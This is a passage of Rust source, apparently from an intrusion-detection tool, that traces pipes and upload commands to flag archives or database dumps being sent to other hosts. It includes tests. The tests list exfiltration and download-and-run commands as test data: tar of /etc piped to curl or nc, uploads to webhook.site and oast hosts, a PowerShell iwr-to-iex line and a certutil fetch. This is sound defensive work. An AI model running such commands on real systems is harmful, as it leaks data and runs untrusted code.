            .filter(|(_, e)| now.duration_since(e.at) >= KEEP)
        {
            let id = *id;
            self.remove(id);
        }
    }

    /// `tar c /etc | gzip | curl -T - https://...`: what is sent, by which
    /// program. `kind`: what a file is, by the directory and the name.
    fn joined(
        &mut self,
        kind: &dyn Fn(&str, &str) -> Option<&'static str>,
    ) -> Vec<(End, Option<ProcInfo>, String)> {
        for e in self.all.values_mut().filter(|e| !e.looked) {
            if let Some(told) = e.sends.as_ref().filter(|_| !e.dir.is_empty()) {
                let files = told.files.iter().filter(|f| !worth_sending(f)).take(4);
                let hit = files.map(|f| (f, kind(&e.dir, f)));
                e.found = hit.filter_map(|(f, k)| Some((f.clone(), k?))).next();
                e.looked = true;
            }
        }
        let mut found = Vec::new();
        for (id, s) in &self.all {
            let (Some(told), false) = (&s.sends, s.settled) else {
                continue;
            };
            let input = s.input.as_ref().filter(|_| told.input);
            if let Some((file, what)) = s.found.as_ref().or(input) {
                found.push((*id, None, format!("{} ({})", file, what)));
                continue;
            }
            if !told.input && told.descriptor.is_none() {
                continue;
            }
            // Back through all that only handed it on.
            let mut chain: Vec<&End> = Vec::new();
            let mut pipe = s.reads;
            while let Some(e) = pipe
                .and_then(|p| self.writers.get(&p))
                .and_then(|i| self.all.get(i))
                .filter(|_| chain.len() < 8)
            {
                chain.push(e);
                pipe = e.reads;
            }
            let Some(first) = chain.last() else {
                continue;
            };
            let from = |e: &End, what: String| (*id, Some(e.p.clone()), what);
            if chain.iter().any(|e| e.packs) {
                // (`tar c / | gzip | curl`: what was packed is said by the
                // first.)
                found.push(from(first, format!("the output of '{}'", first.what())));
                continue;
            }
            let look = |e: &&&End| {
                let mut files = e.files.iter();
                files.find_map(|f| Some((e.p.clone(), f.clone(), kind(&e.dir, f)?)))
            };
            let hit = chain.iter().find_map(|e| look(&e));
            if let Some((p, f, k)) = hit {
                found.push((*id, Some(p), format!("{} ({})", f, k)));
            } else if chain.iter().all(|e| !e.p.cmdline.is_empty()) {
                found.push((*id, None, String::new()));
            }
        }
        let mut out = Vec::new();
        for (id, from, what) in found {
            if what.is_empty() {
                if let Some(e) = self.all.get_mut(&id) {
                    e.settled = true;
                }
            } else if let Some(e) = self.remove(id) {
                out.push((e, from, what));
            }
        }
        out
    }

    /// May one more file be looked into for this user? Reading is cheap, but
    /// this is asked where the kernel must not be kept waiting.
    #[cfg_attr(not(target_os = "linux"), allow(dead_code))]
    fn may_look(&mut self, user: &str, now: Instant) -> bool {
        if self.looks.len() >= 64 && !self.looks.contains_key(user) {
            self.looks.clear();
        }
        let (since, n) = self.looks.entry(user.to_string()).or_insert((now, 0));
        if now.duration_since(*since) >= Duration::from_secs(1) {
            (*since, *n) = (now, 0);
        }
        *n += 1;
        *n <= 20
    }
}

static ENDS: Mutex<Ends> = Mutex::new(Ends::new());

/// What shows of a program as it is opened: a moment later it may be gone.
#[cfg_attr(not(target_os = "linux"), allow(dead_code))]
struct First {
    pid: u32,
    reads: Option<u64>,
    writes: Option<u64>,
    dir: Option<String>,
    /// Empty if it is not there yet.
    cmdline: String,
}

static FIRST: Mutex<Vec<First>> = Mutex::new(Vec::new());

/// The kernel has reported these (process, program): look at all of them
/// before the first is dealt with, which can take a while.
#[cfg(target_os = "linux")]
pub fn first_look<'a>(opened: impl Iterator<Item = (u32, &'a str)>) {
    let mut first = Vec::new();
    for (pid, path) in opened {
        let name = super::starts::file_called(path);
        // (Which program of busybox it is, its arguments tell.)
        let listed = [SENDERS, PACKERS, PASSERS]
            .iter()
            .any(|l| l.contains(&name.as_str()));
        if !listed && !super::starts::many_programs(&name) {
            continue;
        }
        let (reads, writes) = (linux::pipe(pid, 0), linux::pipe(pid, 1));
        if reads.is_none() && writes.is_none() {
            continue;
        }
        first.push(First {
            pid,
            reads,
            writes,
            dir: linux::dir(pid),
            cmdline: linux::cmdline_of(pid, path),
        });
        if first.len() >= 256 {
            break;
        }
    }
    *FIRST.lock().unwrap_or_else(|e| e.into_inner()) = first;
}

/// Called as a program starts, from the threads that hear of it.
#[cfg(target_os = "linux")]
pub fn note(c: &Captured) {
    let pid = c.p.pid;
    let first = {
        let mut all = FIRST.lock().unwrap_or_else(|e| e.into_inner());
        let at = all.iter().position(|f| f.pid == pid);
        at.map(|i| all.swap_remove(i))
    };
    let first = first.as_ref();
    let mut p = c.p.clone();
    if p.cmdline.is_empty() {
        p.cmdline = first.map(|f| f.cmdline.clone()).unwrap_or_default();
    }
    let name = called(&p);
    let of = |list: &[&str]| list.contains(&name.as_str());
    let sender = of(SENDERS);
    if !sender && !of(PACKERS) && !of(PASSERS) {
        return;
    }
    if p.cmdline.is_empty() && name == "cat" {
        // Started far too often to wait for, but in a pipe it matters what it
        // was given.
        p = linux::settled(&p);
    }
    let reads = linux::pipe(pid, 0).or(first.and_then(|f| f.reads));
    let writes = linux::pipe(pid, 1).or(first.and_then(|f| f.writes));
    let mut end = End::of(&p, reads, writes);
    if !sender && end.writes.is_none() {
        return;
    }
    if let Some(fd) = end.sends.as_ref().and_then(|s| s.descriptor) {
        end.reads = linux::pipe(pid, fd);
    }
    let dir = first.and_then(|f| f.dir.clone());
    let dir = dir.or_else(|| linux::dir(pid)).unwrap_or_default();
    // (In a container the same path is another file.)
    if dir.len() <= TEXT && !p.user.starts_with("container-uid:") {
        end.dir = dir;
    }
    if sender {
        let unread = p.cmdline.is_empty();
        if unread || end.sends.as_ref().is_some_and(|s| s.input) {
            end.input = linux::input_file(&p);
        }
        if let (Some(s), None) = (&end.sends, &end.input) {
            end.found = linux::named_file(&p, s, &end.dir);
            end.looked = true;
        }
    }
    let nothing = end.reads.is_none() && end.writes.is_none();
    let read = !p.cmdline.is_empty();
    if nothing && end.found.is_none() && end.input.is_none() && read {
        return;
    }
    let mut q = ENDS.lock().unwrap_or_else(|e| e.into_inner());
    q.add(end);
}

/// Reading such a file can take something from it: what is read from
/// /proc/kmsg is gone for the system's logger.
fn of_the_kernel(file: &Path) -> bool {
    let kernel = ["/dev", "/proc", "/sys"];
    kernel.iter().any(|d| file.starts_with(d)) && !file.starts_with("/dev/shm")
}

pub fn heard() -> Ends {
    std::mem::take(&mut *ENDS.lock().unwrap_or_else(|e| e.into_inner()))
}

#[cfg(target_os = "linux")]
mod linux {
    use super::*;
    use crate::detect::extended::places::Held;
    use std::path::PathBuf;

    fn link(pid: u32, fd: u8) -> Option<String> {
        let l = std::fs::read_link(format!("/proc/{}/fd/{}", pid, fd)).ok()?;
        l.into_os_string().into_string().ok()
    }

    pub fn dir(pid: u32) -> Option<String> {
        let l = std::fs::read_link(format!("/proc/{}/cwd", pid)).ok()?;
        l.into_os_string().into_string().ok()
    }

    /// The pipe behind a descriptor, one with a name (mkfifo) as well.
    pub fn pipe(pid: u32, fd: u8) -> Option<u64> {
        if let Some(n) = procs::pipe_at(pid, fd) {
            return Some(n);
        }
        let l = link(pid, fd).filter(|l| l.starts_with('/') && !l.starts_with("/dev/"))?;
        if !Places::of_process(pid).near(Path::new("/"), Path::new(&l)) {
            return None;
        }
        let f = places::at_once(Path::new(&format!("/proc/{}/fd/{}", pid, fd)))?;
        // (Not to be taken for the number of a nameless one.)
        f.is_fifo().then_some((1 << 63) | (f.id.0 << 40) ^ f.id.1)
    }

    /// The program is just being opened: its arguments are there a moment
    /// later.
    pub fn settled(p: &ProcInfo) -> ProcInfo {
        for _ in 0..5 {
            let now = procs::read_proc(p.pid, &HashMap::new());
            if let Some(now) = now.filter(|n| n.start == p.start && n.exe == p.exe) {
                return ProcInfo {
                    cmdline: now.cmdline,
                    ..p.clone()
                };
            }
            std::thread::sleep(Duration::from_micros(50));
        }
        p.clone()
    }

    /// The command line, if the process runs this program by now.
    pub fn cmdline_of(pid: u32, path: &str) -> String {
        let runs = std::fs::read_link(format!("/proc/{}/exe", pid));
        if !runs.is_ok_and(|r| r == Path::new(path)) {
            return String::new();
        }
        let now = procs::read_proc(pid, &HashMap::new());
        now.map(|p| p.cmdline).unwrap_or_default()
    }

    /// May this be looked into now? (Even which mounts there are takes a while
    /// to read.)
    fn may(p: &ProcInfo) -> bool {
        let mut q = ENDS.lock().unwrap_or_else(|e| e.into_inner());
        q.may_look(&p.user, Instant::now())
    }

    fn look(p: &ProcInfo, file: &Held, name: &str) -> Option<(String, &'static str)> {
        let batch = called(p) == "sftp";
        let head = file.read(HEAD * if batch { 8 } else { 1 })?;
        if batch {
            return Some((short(&put(&head)?), "named in its commands"));
        }
        Some((short(name), kind_of(name, &head)?))
    }

    /// The packed file that is this program's standard input.
    pub fn input_file(p: &ProcInfo) -> Option<(String, &'static str)> {
        let l = link(p.pid, 0).filter(|l| l.starts_with('/'))?;
        let name = l.strip_suffix(" (deleted)").unwrap_or(&l);
        if of_the_kernel(Path::new(&l)) {
            return None;
        }
        if worth_sending(name) && called(p) != "sftp" {
            return Some((short(name), "by its name"));
        }
        if !may(p) {
            return None;
        }
        // (What it has there can be another file at any moment.)
        let file = Held::top(&format!("/proc/{}/fd/0", p.pid)).ok()?;
        let l = std::fs::read_link(file.path()).ok()?;
        let l = l.to_str().filter(|l| l.starts_with('/'))?;
        let shown = l.strip_suffix(" (deleted)").unwrap_or(l);
        let name = Path::new(shown);
        let near = Places::of_process(p.pid).near(Path::new("/"), name);
        if of_the_kernel(name) || !near {
            return None;
        }
        let open = file.quick()?;
        let theirs = format!("/proc/{}/root/", p.pid);
        let known = [&theirs, "/"].map(|top| places::has_name(top, name, &open));
        known.contains(&true).then(|| look(p, &file, shown))?
    }

    /// One of the files it was given by a name that does not say what it is.
    pub fn named_file(p: &ProcInfo, told: &Sends, dir: &str) -> Option<(String, &'static str)> {
        let batch = called(p) == "sftp";
        if dir.is_empty() || p.user.starts_with("container-uid:") {
            return None;
        }
        let mut files = told
            .files
            .iter()
            .filter(|f| batch || !worth_sending(f))
            .take(4)
            .peekable();
        files.peek()?;
        if !may(p) {
            return None;
        }
        let places = Places::of_process(p.pid);
        let at = PathBuf::from(dir);
        files.find_map(|f| {
            let path = places.real(Path::new("/"), &at.join(f))?;
            if of_the_kernel(&path) {
                return None;
            }
            let file = places::held(&path).ok()?;
            look(p, &file, &path.to_string_lossy()).map(|(_, k)| (short(f), k))
        })
    }
}

// ------------------------------------------------------------------- judged

/// `curl -T /tmp/x.tgz https://...`: told by the command alone.
pub fn sent_file(p: &ProcInfo, memory: &mut Memory) -> Option<Finding> {
    let told = sends(p)?;
    // (For sftp it is the file with its commands.)
    let file = told
        .files
        .iter()
        .find(|f| worth_sending(f) && called(p) != "sftp");
    let what = match (file, &told.from) {
        (Some(f), _) => f.clone(),
        (None, Some(from)) => format!("the output of '{}'", from),
        _ => return None,
    };
    report(p, &told, &what, memory)
}

/// What went through a pipe, or came from a file under another name.
pub fn sent(ends: &mut Ends, cfg: &crate::config::Config, memory: &mut Memory) -> Vec<Finding> {
    let places = std::cell::OnceCell::new();
    let kind = |dir: &str, file: &str| {
        let root = Path::new("/");
        let places = places.get_or_init(Places::now);
        let path = places.real(root, &Path::new(dir).join(file))?;
        let head = (!of_the_kernel(&path)).then(|| places::read(&path, HEAD))??;
        kind_of(file, &head)
    };
    let mut out = Vec::new();
    for (end, from, what) in ends.joined(&kind) {
        let Some(told) = &end.sends else { continue };
        if procs::allowed(&end.p, cfg) || from.as_ref().is_some_and(|p| procs::allowed(p, cfg)) {
            continue;
        }
        out.extend(report(&end.p, told, &what, memory).map(|f| {
            let command = from.map(|p| shown(&p.cmdline)).unwrap_or_default();
            f.ev("sender_cmdline", clip(&command, 500))
        }));
    }
    out
}

fn report(p: &ProcInfo, told: &Sends, what: &str, memory: &mut Memory) -> Option<Finding> {
    let name = called(p);
    let to = told.to();
    // All of them count: one that is known must not hide another.
    let mut all: Vec<&String> = told.hosts.iter().chain(&told.via).collect();
    all.sort();
    all.dedup();
    let known = match all[..] {
        // (Such as `curl -K file`: what is in there is not known.)
        [] => format!("? {}", without_numbers(&clip(&p.cmdline, 200))),
        _ => all.iter().map(|s| s.as_str()).collect::<Vec<_>>().join(","),
    };
    // (This host itself counts too: a tunnel starts here.)
    let key = format!("{}|{}|{}", p.user, name, known);
    if !memory.uploads.learn(key.clone()) {
        return None;
    }
    let to = if to.is_empty() { "another host" } else { &to };
    let logs_in = LOGS_IN.contains(&name.as_str());
    let (severity, often) = if logs_in {
        (Severity::Low, "Backups and deployments do this every day: each destination is reported once. Is this one of yours?")
    } else {
        (Severity::Medium, "Intruders take data out like this. A backup or a deployment can do the same: each destination is reported once.")
    };
    Some(
        procs::base(
            RULE,
            severity,
            format!("{} sends packed files to {}", name, to),
            p,
        )
        .key(key)
        .detail(format!(
            "{} is sending {} to {}. {}",
            name,
            clip(&shown(what), 300),
            to,
            often
        ))
        .ev("destination", told.to())
        .ev("through", told.via.join(", "))
        .ev("sent", clip(&shown(what), 300)),
    )
}

#[cfg(test)]
mod tests {
    use super::super::starts::tests::p;
    use super::*;
    use crate::detect::extended::anything;

    fn told(cmd: &str) -> Sends {
        let exe = format!("/usr/bin/{}", cmd.split(' ').next().unwrap());
        sends(&p(1, 0, &exe, cmd)).unwrap_or_default()
    }

    fn strings(v: &[&str]) -> Vec<String> {
        v.iter().map(|s| s.to_string()).collect()
    }

    #[test]
    fn sites_where_anybody_can_leave_something_for_somebody() {
        let site = |exe: &str, cmd: &str| {
            let t = dropped(&p(9, 1, exe, cmd))?;
            assert_eq!(t.finding.severity, Severity::Medium, "never more");
            Some((t.key, t.finding.evidence["destination"].clone()))
        };
        let long = format!("{}.oast.fun", ["a".repeat(60), "b".repeat(60)].join("."));
        for (cmd, key, host) in [
            (
                "curl https://webhook.site/ab-12",
                "curl|webhook.site",
                "webhook.site",
            ),
            (
                "curl -sd out=root webhook.site/ab",
                "curl|webhook.site",
                "webhook.site",
            ),
            (
                "curl -T x.tgz https://transfer.sh/x",
                "curl|transfer.sh",
                "transfer.sh",
            ),
            (
                "curl --resolve a.example.com:443:x.oast.pro https://a.example.com/",
                "curl|oast.pro",
                "x.oast.pro",
            ),
            (
                "curl -x http://x.oast.pro:80 https://a.example.com/",
                "curl|oast.pro",
                "x.oast.pro",
            ),
            (
                "wget -qO- http://AB.Oast.Fun./x",
                "wget|oast.fun",
                "ab.oast.fun.",
            ),
            (
                "dig +short c2VjcmV0.oast.fun @192.0.2.1",
                "dig|oast.fun",
                "c2vjcmv0.oast.fun",
            ),
            (&*format!("curl https://{long}/"), "curl|oast.fun", &*long),
            (
                "http POST webhook.site/x a=b",
                "http|webhook.site",
                "webhook.site",
            ),
            (
                "nc x.requestcatcher.com 80",
                "nc|requestcatcher.com",
                "x.requestcatcher.com",
            ),
            (
                "python3 -c import urllib.request as u;u.urlopen('https://webhook.site/x')",
                "python3|webhook.site",
                "webhook.site",
            ),
            (
                "pwsh -c iwr(\"https://0x0.st/a.ps1\")|iex",
                "pwsh|0x0.st",
                "0x0.st",
            ),
        ] {
            let exe = format!("/usr/bin/{}", cmd.split(' ').next().unwrap());
            assert_eq!(site(&exe, cmd), Some((key.into(), host.into())), "{}", cmd);
        }
        let windows = [
            ("curl", "curl.exe -o x https://temp.sh/a"),
            (
                "certutil",
                "certutil.exe -urlcache -f https://temp.sh/a b.exe",
            ),
        ];
        for (name, cmd) in windows {
            let exe = format!(r"C:\Windows\System32\{}.exe", name);
            assert_eq!(site(&exe, cmd).unwrap().0, format!("{}|temp.sh", name));
        }
        for cmd in [
            "curl https://hooks.slack.com/services/x",
            "curl https://discord.com/api/webhooks/x",
            "curl https://api.github.com/x",
            "curl https://hc-ping.com/x",
            "curl https://webhook.site.example.com/",
            "curl https://mywebhook.site/",
            "curl https://example.com/?u=webhook.site",
            "curl -o webhook.site https://example.com/",
            "grep -r webhook.site /etc",
            "python3 /srv/x.py https://webhook.site/x",
            // (Its child is judged.)
            "sh -c curl https://webhook.site/x",
            "curl",
        ] {
            let exe = format!("/usr/bin/{}", cmd.split(' ').next().unwrap());
            assert_eq!(site(&exe, cmd), None, "{}", cmd);
        }
        let mut f = dropped(&p(9, 1, "/usr/bin/curl", "curl https://file.io/x")).unwrap();
        assert!(f.finding.title.ends_with("a site for passing on files"));
        f = dropped(&p(9, 1, "/usr/bin/curl", "curl https://oast.me/x")).unwrap();
        assert!(f.finding.title.ends_with("keeps what it is sent"));
    }

    #[test]
    fn what_a_command_sends() {
        for (cmd, file) in [
            ("curl -T x.tgz http://192.0.2.1/", "x.tgz"),
            ("curl -sT x.tgz http://192.0.2.1/", "x.tgz"),
            ("curl -sSfTx.tgz http://192.0.2.1/", "x.tgz"),
            ("curl -sSF f=@x.tgz http://192.0.2.1/", "x.tgz"),
            ("curl -F f=@x.tgz;type=a/b http://192.0.2.1/", "x.tgz"),
            ("curl -F \"f=<x.tgz\" http://192.0.2.1/", "x.tgz"),
            ("curl -sd @x.sql 192.0.2.1", "x.sql"),
            ("curl --data-binary @x.tgz http://192.0.2.1/", "x.tgz"),
            ("curl --data-bin @x.tgz http://192.0.2.1/", "x.tgz"),
            ("curl --data-urlencode d@x.tgz http://192.0.2.1/", "x.tgz"),
            ("curl --json @db.sql http://192.0.2.1/", "db.sql"),
            ("curl --upload-file=x.tgz http://192.0.2.1/", "x.tgz"),
            ("wget --post-file=x.tgz http://192.0.2.1/", "x.tgz"),
            ("wget -qO /dev/null --post-file x.tgz 192.0.2.1/", "x.tgz"),
            ("socat -u FILE:x.tgz TCP:192.0.2.1:443", "x.tgz"),
            ("socat OPEN:x.tgz,rdonly OPENSSL:192.0.2.1:443", "x.tgz"),
            ("scp -P 22 -i k x.tgz ann@192.0.2.1:/srv", "x.tgz"),
            ("rsync -a --timeout 5 x.tgz 192.0.2.1:", "x.tgz"),
            ("rsync x.tgz rsync://192.0.2.1/m/", "x.tgz"),
            ("rsync x.tgz 192.0.2.1::m", "x.tgz"),
        ] {
            let t = told(cmd);
            assert_eq!(t.files, strings(&[file]), "{}", cmd);
            assert_eq!(t.hosts, strings(&["192.0.2.1"]), "{}", cmd);
        }
        for cmd in [
            "curl -T - http://192.0.2.1/",
            "curl -sT- http://192.0.2.1/",
            "curl -d @- http://192.0.2.1/",
            "curl -F f=@- http://192.0.2.1/",
            "curl -K c.cfg",
            "wget --post-file=- http://192.0.2.1/",
            "wget --post-file /dev/stdin http://192.0.2.1/",
            "nc -N -w 2 192.0.2.1 443",
            "nc -Nw2 192.0.2.1 443",
            "openssl s_client -quiet -connect 192.0.2.1:443",
            "socat - TCP:192.0.2.1:443",
            "ssh -o BatchMode=yes u@192.0.2.1 tar xz -n",
            "telnet 192.0.2.1 23",
        ] {
            let t = told(cmd);
            assert!(t.input && t.files.is_empty(), "{}", cmd);
            assert!(cmd.contains("-K") || t.hosts == ["192.0.2.1"], "{}", cmd);
        }
        assert_eq!(told("curl -T /dev/fd/63 192.0.2.1").descriptor, Some(63));
        assert_eq!(told("nc -l -p 9000").to(), "whoever connects to port 9000");
        let t = told("socat EXEC:tar TCP:192.0.2.1:443");
        assert_eq!(t.from.as_deref(), Some("tar"));
        for cmd in [
            "curl http://192.0.2.1/x.tgz -o x.tgz",
            "curl --data-raw @x.tgz http://192.0.2.1/",
            "curl -d a=b@x.tgz http://192.0.2.1/",
            "wget http://192.0.2.1/x.tgz",
            "scp ann@192.0.2.1:/x.tgz .",
            "scp x.tgz /srv/copy",
            "rsync -a /srv/x.tgz /backup/",
            "rsync --server -logDtpr . x.tgz",
            "nc -z 192.0.2.1 443",
            "ssh -N -L 80:a:80 192.0.2.1",
            "openssl x509 -in a.pem",
            "socat FILE:x.tgz UNIX-CONNECT:/run/x",
        ] {
            assert_eq!(told(cmd), Sends::default(), "{}", cmd);
        }
    }

    #[test]
    fn where_it_goes() {
        for (cmd, to) in [
            ("curl -T x.tgz 192.0.2.1:9443/a", "192.0.2.1"),
            ("curl -T x.tgz backup:9443/a", "backup"),
            (
                "curl -e http://known.example.com/ -T x.tgz http://192.0.2.4:9/",
                "192.0.2.4",
            ),
            (
                "curl -T x.tgz -H Authorization: Bearer aa.bb.c1c example.com",
                "example.com",
            ),
            (
                "curl -T x.tgz example.com -H Authorization: Bearer aa.bb.c1c",
                "example.com",
            ),
            (
                "curl -u ann:pw -T x.tgz ftp://ann:pw@example.com/",
                "example.com",
            ),
            ("curl -T a.tgz http://[2001:db8::1]:80/", "[2001:db8::1]"),
            (
                "curl -T a.tgz http://192.0.2.1 -T b.tgz http://192.0.2.2",
                "192.0.2.1, 192.0.2.2",
            ),
            ("curl -T my file.tgz http://192.0.2.1/", "192.0.2.1"),
            // Nothing that looks like one: then none.
            ("curl -T my file.tgz", ""),
            ("scp x.tgz scp://ann@example.com:22/x", "example.com"),
        ] {
            assert_eq!(told(cmd).to(), to, "{}", cmd);
        }
    }

    #[test]
    fn each_new_destination_once() {
        let mut m = Memory::default();
        let mut new = |cmd: &str| {
            let exe = format!("/usr/bin/{}", cmd.split(' ').next().unwrap());
            sent_file(&p(1, 0, &exe, cmd), &mut m)
                .map(|f| (f.severity, f.evidence.get("destination").cloned()))
        };
        let medium = |h: &str| Some((Severity::Medium, Some(h.to_string())));
        assert_eq!(
            new("curl -T x.tgz http://backup.example.com/"),
            medium("backup.example.com")
        );
        assert_eq!(new("curl -T y.tgz http://backup.example.com/z"), None);
        // The known host is only named.
        let via = [
            "curl -e http://backup.example.com/ -T y.tgz http://192.0.2.4/",
            "curl -T y.tgz http://backup.example.com/ http://192.0.2.5/",
            "curl -T y.tgz --resolve backup.example.com:80:192.0.2.6 http://backup.example.com/",
            "curl -T y.tgz --connect-to ::192.0.2.6:80 http://backup.example.com/",
            "curl -T y.tgz -x 192.0.2.7:1080 http://backup.example.com/",
        ];
        assert_eq!(via.iter().filter(|c| new(c).is_some()).count(), 4);
        assert_eq!(new("curl -T y.tgz 192.0.2.8:9/a"), medium("192.0.2.8"));
        assert_eq!(new("curl -T y.tgz 192.0.2.9:9/a"), medium("192.0.2.9"));
        let low = new("scp y.tgz ann@backup.example.com:");
        assert_eq!(low.unwrap().0, Severity::Low);
        assert_eq!(new("scp z.tgz ann@backup.example.com:"), None);
        assert_eq!(new("scp notes.txt ann@192.0.2.1:"), None);
        assert_eq!(new("curl -T photo.jpg http://192.0.2.20/"), None);
    }

    #[test]
    fn packed_by_name() {
        for f in [
            "/tmp/x.tar.gz",
            "X.TGZ",
            "a.tar.gz.partaa",
            "a.tar.gz.ab",
            "a.tar.gz.aab",
            "a.7z.001",
            "a.zip.z01",
            "a.part1.rar",
            "/etc/shadow",
            "db.sql.1",
        ] {
            assert!(worth_sending(f), "{}", f);
        }
        for f in [
            "x.tar.gz.asc",
            "x.tar.gz.md5",
            "libx.so.1",
            "a.jpg",
            "notes.txt",
            "report.pdf",
            "x.log.1",
            "",
        ] {
            assert!(!worth_sending(f), "{}", f);
        }
    }

    #[test]
    fn packed_by_content() {
        let mut tar = vec![0u8; 512];
        tar[257..262].copy_from_slice(b"ustar");
        for (name, head, want) in [
            ("x.dat", &b"\x1f\x8b\x08\0"[..], Some("gzip")),
            (".cache-1", b"PK\x03\x04\x14", Some("zip")),
            ("report.pdf", b"7z\xbc\xaf\x27\x1c\0", Some("7z")),
            ("x", &tar, Some("tar")),
            ("x.txt", b"-- MySQL dump 10.13", Some("database dump")),
            ("letter.docx", b"PK\x03\x04\x14", None),
            ("app.jar", b"PK\x03\x04\x14", None),
            ("report.pdf", b"%PDF-1.7", None),
            ("x.csv", b"id,name\n1,ann\n", None),
            ("x", b"", None),
        ] {
            assert_eq!(kind_of(name, head), want, "{}", name);
        }
        assert_eq!(
            put(b"cd /in\nput notes.txt\n-put /srv/x.tgz\n").as_deref(),
            Some("/srv/x.tgz")
        );
        assert_eq!(put(b"get /srv/x.tgz\nput a.txt\n"), None);
    }

    fn end(cmd: &str, reads: Option<u64>, writes: Option<u64>) -> End {
        let exe = format!("/usr/bin/{}", cmd.split(' ').next().unwrap());
        End::of(&p(60, 40, &exe, cmd), reads, writes)
    }

    fn found(all: Vec<End>) -> Vec<Finding> {
        let mut e = Ends::new();
        all.into_iter().for_each(|x| e.add(x));
        let cfg = crate::config::Config::default();
        sent(&mut e, &cfg, &mut Memory::default())
    }

    #[test]
    fn an_archive_through_a_pipe() {
        let send = "curl -sS -X POST --data-binary @- http://192.0.2.1/";
        let f = found(vec![
            end("tar c /etc", None, Some(7)),
            end("gzip -9", Some(7), Some(8)),
            end(send, Some(8), None),
        ]);
        assert_eq!(f.len(), 1);
        assert_eq!(f[0].evidence["sender_cmdline"], "tar c /etc");
        assert_eq!(f[0].evidence["destination"], "192.0.2.1");
        // Whichever is heard of first, and whatever only hands it on.
        for between in [
            "dd bs=64k",
            "tee /dev/null",
            "pv -q",
            "cat",
            "head -c 9G",
            "base64",
            "openssl enc -aes-256-cbc -k x",
        ] {
            for to in [
                send,
                "nc 192.0.2.1 443",
                "curl -K c.cfg",
                "ssh 192.0.2.1 cat",
            ] {
                let f = found(vec![
                    end(to, Some(8), None),
                    end(between, Some(7), Some(8)),
                    end("tar c /etc", None, Some(7)),
                ]);
                assert_eq!(f.len(), 1, "{} | {}", between, to);
            }
        }
        for (from, to) in [
            ("tar xz", send),
            ("tar c /etc", "curl -s http://192.0.2.1/"),
            ("gzip -dc", send),
            ("cat notes.txt", send),
            ("dd if=/dev/zero", "nc 192.0.2.1 443"),
            ("tar c /etc", "scp notes.txt 192.0.2.1:"),
        ] {
            let v = vec![end(from, None, Some(7)), end(to, Some(7), None)];
            assert!(found(v).is_empty(), "{} | {}", from, to);
        }
        for from in [
            "cat x.tar.gz",
            "zcat x.sql.gz",
            "gzip -cd x.sql.gz",
            "dd if=/dev/sda bs=1M",
            "head -c 100 x.tgz",
        ] {
            // (`zcat` is a script that runs gzip.)
            let from = from.replace("zcat", "gzip -cd");
            let v = vec![
                end(&from, None, Some(7)),
                end("nc 192.0.2.1 443", Some(7), None),
            ];
            assert_eq!(found(v).len(), 1, "{}", from);
        }
        let other = vec![end("tar c /etc", None, Some(9)), end(send, Some(7), None)];
        assert!(found(other).is_empty(), "another pipe");
        // No password goes out with it.
        let f = found(vec![
            end("mysqldump -pabc123 shop", None, Some(7)),
            end(send, Some(7), None),
        ]);
        let all = format!("{:?}", f[0]);
        assert!(all.contains("mysqldump -p***") && !all.contains("abc123"));
    }

    #[test]
    fn a_file_that_does_not_say_what_it_is() {
        let look = |_: &str, f: &str| (f == "x.dat").then_some("gzip");
        let run = |from: &str| {
            let mut e = Ends::new();
            e.add(end(from, None, Some(7)));
            e.add(end("nc 192.0.2.1 443", Some(7), None));
            let first = e.joined(&look);
            let again = e.joined(&|_, _| panic!("looked at once"));
            assert!(again.is_empty());
            first.into_iter().map(|(_, _, what)| what).next()
        };
        assert_eq!(run("cat x.dat").as_deref(), Some("x.dat (gzip)"));
        assert_eq!(run("cat x.txt"), None);
        // Its arguments came late, and say that it does not send it.
        for (cmd, n) in [("curl -T - 192.0.2.1", 1), ("curl http://192.0.2.1/", 0)] {
            let mut s = End::of(&p(61, 40, "/usr/bin/curl", ""), None, None);
            s.input = Some(("/srv/x.dat".into(), "gzip"));
            s.read(&p(61, 40, "/usr/bin/curl", cmd));
            assert_eq!(found(vec![s]).len(), n, "{}", cmd);
        }
        let mut s = End::of(&p(61, 40, "/usr/bin/curl", ""), None, None);
        s.dir = "/srv".into();
        s.read(&p(61, 40, "/usr/bin/curl", "curl -T x.dat 192.0.2.1"));
        let mut e = Ends::new();
        e.add(s);
        assert_eq!(e.joined(&look)[0].2, "x.dat (gzip)");
        // What was found as it started.
        let mut s = end("nc 192.0.2.1 443", None, None);
        s.found = Some(("/srv/x.dat".into(), "gzip"));
        let f = found(vec![s]);
        assert_eq!(f[0].evidence["sent"], "/srv/x.dat (gzip)");
    }

    #[test]
    fn arguments_that_are_read_later() {
        let mut e = Ends::new();
        e.add(End::of(&p(60, 40, "/usr/bin/cat", ""), None, Some(7)));
        e.add(End::of(&p(61, 40, "/usr/bin/nc", ""), Some(7), None));
        assert!(e.joined(&|_, _| None).is_empty());
        let started = [
            p(60, 40, "/usr/bin/cat", "cat x.tgz"),
            p(61, 40, "/usr/bin/nc", "nc 192.0.2.1 443"),
        ]
        .map(|p| Captured {
            started_by: Vec::new(),
            opened: true,
            p,
            ancestors: Vec::new(),
            program: None,
            socket: None,
            pipe: None,
            memory: Default::default(),
        });
        e.take_up(Ends::new(), &started);
        assert_eq!(e.joined(&|_, _| None).len(), 1);
    }

    #[test]
    fn nobody_fills_the_memory_or_pushes_others_out() {
        let mut e = Ends::new();
        e.add(end("tar c /etc", None, Some(7)));
        e.add(end("curl -T - http://192.0.2.1/", Some(7), None));
        let long = "\u{1F600}".repeat(4090);
        for i in 0..5000 {
            let mut x = p(1000 + i, 1, "/home/ann/tar", &format!("tar c {}", long));
            x.user = "ann".into();
            e.add(End::of(
                &x,
                Some(100 + u64::from(i)),
                Some(101 + u64::from(i)),
            ));
        }
        assert_eq!(e.all.len(), EACH + 2);
        assert!(e.all.values().all(|x| x.p.cmdline.len() <= TEXT));
        assert!(e.writers.len() <= e.all.len() && e.users.len() == 2);
        assert_eq!(e.joined(&|_, _| None).len(), 1);
        for i in 0..20 {
            for k in 0..100u32 {
                let mut x = p(9000 + k, 1, "/usr/bin/tar", "tar c x");
                x.user = format!("u{}", i);
                e.add(End::of(&x, None, Some(u64::from(10_000 + i * 100 + k))));
            }
        }
        assert_eq!(e.all.len(), MOST);
        e.forget(Instant::now() + KEEP);
        assert!(e.all.is_empty() && e.writers.is_empty() && e.users.is_empty());
        let now = Instant::now();
        let looks = |e: &mut Ends, at| (0..30).filter(|_| e.may_look("ann", at)).count();
        assert_eq!(looks(&mut e, now), 20);
        assert!(e.may_look("root", now));
        assert_eq!(looks(&mut e, now + Duration::from_secs(1)), 20);
    }

    /// 30,000 starts of programs with pipes in one pass.
    #[test]
